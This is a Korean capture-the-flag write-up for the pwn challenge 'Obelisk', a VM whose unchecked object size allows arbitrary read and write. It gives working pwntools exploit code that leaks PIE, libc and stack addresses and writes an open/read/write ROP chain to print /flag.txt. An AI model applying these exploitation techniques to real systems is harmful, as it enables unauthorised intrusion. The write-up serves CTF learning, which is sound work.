# BYPASS CTF 2026-27 Quals - [Pwn] Obelisk

| 분야 | 점수 | 풀이 |
|---|---|---|
| Pwn | 100 | 2026-12-27 10:08 KST |

### Description

> It executes the program you send it, one instruction at a time. The flag is at `/flag.txt` on the server.
>
> `nc <server> 9104`

<br>

### Analysis

길이 4바이트와 프로그램을 보내면 실행해주는 VM이다.

PIE, Full RELRO, 카나리가 모두 켜져있다.

디스어셈블해보니 명령은 4바이트이고 첫 바이트를 `0x5a`와 xor한 값이 opcode였다.

1번 명령은 bss에 인라인 객체를 만든다.

데이터 자리는 `0x40`바이트인데 크기에는 레지스터 값이 검사없이 그대로 들어간다.

![크기를 검사하지 않는 1번 명령](img/01.png)

읽기, 쓰기 명령은 `offset + 8`을 이 크기와 비교하고 바로 접근한다.

![크기만 믿는 읽기 명령](img/02.png)

크기를 `-1`로 만들면 `pie+0x4100` 기준으로 어디든 읽고 쓸 수 있을것 같다.

레지스터를 출력하는 명령과 입력받는 명령도 있어서, 유출된 값으로 주소를 계산해 같은 연결에 다시 넣을 수 있다.

<br>

### 삽질

로컬에서는 가짜 플래그가 읽혔는데 첫 원격 실행은 주소 유출까지만 되고 죽었다. 음?

```text
[*] return slot index: [42]
[*] ret slot= 0x7ffc21f7ae98
Traceback (most recent call last):
  File "/w/work/solve.py", line 46, in <module>
    r = ROP(libc)
...
ValueError: opcode EXTENDED_ARG not allowed
```

서버 문제가 아니라 pwntools의 `ROP()`가 로컬 실행때 저장한 gadget 캐시를 읽다가 낸 에러였다.

`libc.search`로 gadget을 직접 찾도록 바꿨다.

<br>

### Exploit

먼저 객체 크기를 `-1`로 만들고 읽기 243번, 쓰기 32번을 하는 프로그램을 보냈다.

PIE, libc, `environ` 순서로 읽고, `environ` 아래 스택 240칸에서 VM 함수의 리턴 주소 `pie+0x1b1a`를 찾았다.

```python
# libc: 첨부된 libc.so.6을 연 ELF, io: 서버 연결. log.info와 assert 줄은 뺐다
OBJ0 = 0x4100            # obj[0] 인라인 데이터(PIE 기준)
VMRET = 0x1b1a           # VM 함수가 돌아갈 주소(PIE 기준)
M64 = (1 << 64) - 1
NR, NS, NW = 3, 240, 32  # 단일 읽기, 스택 훑기, 쓰기 횟수

# pop rdi; ret / pop rsi; ret / pop rdx; pop r12; ret (libc 파일 기준 오프셋)
G = [next(libc.search(c, executable=True)) for c in (b'\x5f\xc3', b'\x5e\xc3', b'\x5a\x41\x5c\xc3')]

ins = lambda op, b=0, c=0, s=0: bytes([op ^ 0x5a, b, c, s])
prog  = ins(9, 0) + p64(M64)                                   # r0 = -1
prog += ins(1, 0, 0)                                           # obj0.size = r0
prog += (ins(11, 1) + ins(4, 2, 0, 1) + ins(10, 2)) * (NR + NS)  # in r1; r2 = obj0[r1]; out r2
prog += (ins(11, 1) + ins(11, 3) + ins(3, 0, 1, 3)) * NW         # in r1, r3; obj0[r1] = r3
prog += ins(0)
# ...
io.send(p32(len(prog)) + prog)
io.recvuntil(b'obelisk online.\n')

def rd(off):
    io.send(p64(off & M64)); return u64(io.recvn(8))

pie = rd(0x4008 - OBJ0) - 0x4008
base = pie + OBJ0
libc.address = rd(0x3fb8 - OBJ0) - libc.sym['read']
env = rd(libc.sym['environ'] - base)

io.send(b''.join(p64((env - 8 * i - base) & M64) for i in range(NS)))
st = [u64(io.recvn(8)) for _ in range(NS)]
hit = [i for i in range(1, NS) if st[i] == pie + VMRET and st[i - 1] >> 32 == len(prog)]
ret = env - 8 * hit[0]
```

거리를 고정하지 않은 덕에 로컬은 41칸, 원격은 42칸으로 달랐는데도 그대로 맞았다.

seccomp 허용 목록에 `execve`가 없으므로 쉘 대신 open, read, write ROP로 `/flag.txt`를 읽어야한다.

```python
rdi, rsi, rdx = (libc.address + o for o in G)
path, buf = pie + 0x4300, pie + 0x4400
call3 = lambda f, a, b, c: [rdi, a, rsi, b, rdx, c] + [0] + [libc.sym[f]]
rop  = [rdi, 0, libc.sym['close']]                 # 다음 open이 fd 0을 돌려주게 한다
rop += [rdi, path, rsi, 0, libc.sym['open']]
rop += call3('read', 0, buf, 0x80) + call3('write', 1, buf, 0x80)
rop += [rdi, 0, libc.sym['_exit']]
w = [(path, u64(b'/flag.tx')), (path + 8, u64(b't'.ljust(8, b'\0')))]
w += [(ret + 8 * i, v) for i, v in enumerate(rop)]
w += [(buf + 0x90, 0)] * (NW - len(w))             # 남은 쓰기 횟수는 빈 자리로 채운다
io.send(b''.join(p64((a - base) & M64) + p64(v) for a, v in w))
```

```text
[*] pie     = 0x641e5fa7a000
[*] libc    = 0x77949c933000
[*] environ = 0x7ffda43e8e58
[*] return slot index: [42]
[*] ret slot= 0x7ffda43e8d08
[*] writes: 29
...
BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}
```

flag is

***BYPASS_CTF{0b3l1sk_c00k13_typ3_c0nfus10n_4bf63c49}***
